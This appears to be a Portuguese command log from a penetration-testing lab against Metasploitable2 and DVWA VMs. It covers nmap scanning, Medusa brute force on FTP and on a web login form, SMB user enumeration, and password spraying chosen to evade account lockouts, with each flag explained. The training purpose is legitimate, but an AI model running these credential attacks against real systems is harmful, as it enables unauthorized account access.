# Histórico de comandos utilizados

Este arquivo reúne, em ordem, os comandos executados durante o laboratório.
Substitua os IPs de exemplo pelos IPs reais das suas VMs (descubra com `ip a`
dentro de cada máquina).

## 1. Verificação de conectividade entre as VMs

```bash
ping -c 4 192.168.56.102
```

- `ping`: testa se um host responde na rede.
- `-c 4`: envia apenas 4 pacotes e para (sem isso, o ping roda indefinidamente).
- `192.168.56.102`: IP da Metasploitable2 (ajuste para o seu ambiente).

## 2. Reconhecimento de portas e serviços com Nmap

```bash
nmap -sV -p- 192.168.56.102
```

- `-sV`: detecta a versão do serviço rodando em cada porta aberta.
- `-p-`: varre todas as 65535 portas (sem isso, o Nmap varre só as mais comuns).
- Guarde a saída completa para colar no README (seção de Reconhecimento).

## 3. Força bruta em FTP com Medusa

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

- `-h`: endereço IP do alvo.
- `-U`: caminho da wordlist de usuários.
- `-P`: caminho da wordlist de senhas.
- `-M ftp`: módulo do Medusa usado para o protocolo FTP.

## 4. Validação do acesso encontrado

```bash
ftp 192.168.56.102
```

Após o Medusa indicar uma combinação válida (linha com `ACCOUNT FOUND`),
entre manualmente com esse usuário e senha para confirmar o acesso. Isso prova
que a credencial encontrada realmente funciona, e não é um falso positivo.

## 5. Enumeração de usuários SMB

```bash
enum4linux -U 192.168.56.102
```

- `-U`: pede para listar os usuários encontrados via SMB (null session).

Use os nomes de usuário retornados para montar a wordlist usada no password
spraying (passo seguinte).

## 6. Password spraying em SMB com Medusa

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios_smb.txt -p "123456" -M smbnt
```

- `-p`: uma única senha, testada contra todos os usuários da lista.
- `-M smbnt`: módulo do Medusa para SMB/NTLM.

Diferente do passo 3 (muitas senhas, poucos usuários), aqui é o oposto:
poucas senhas comuns, testadas contra muitos usuários. Essa técnica é usada
justamente para evitar bloqueios de conta por excesso de tentativas no mesmo
usuário.

## 7. Automação em formulário web (DVWA)

Antes de rodar o comando, é preciso:

1. Acessar o DVWA pelo navegador da Kali e fazer login (usuário padrão
   `admin` / senha `password`).
2. Ajustar o nível de segurança do DVWA para "low" (DVWA Security).
3. Abrir a página de login com "Inspecionar elemento" e identificar os nomes
   dos campos do formulário (geralmente `username` e `password`) e a
   mensagem de erro exibida quando o login falha.
4. Copiar o valor do cookie `PHPSESSID` da sua sessão atual.

```bash
medusa -h 192.168.56.103 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
-M web-form \
-m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
-m COOKIE:"PHPSESSID=coloque_aqui_o_valor_do_cookie; security=low"
```

- `-M web-form`: módulo do Medusa para formulários web.
- `FORM:`: define a URL do formulário e como os campos de usuário e senha são
  enviados (`^USER^` e `^PASS^` são substituídos automaticamente).
- `F=Login failed`: texto que aparece na página quando o login falha. O Medusa
  usa isso para saber se a tentativa funcionou ou não.
- `COOKIE:`: necessário porque o DVWA exige uma sessão autenticada e o nível
  de segurança configurado para funcionar.

Anote na documentação final o texto exato de erro que você encontrou na sua
instalação, pois ele muda conforme a versão do DVWA.
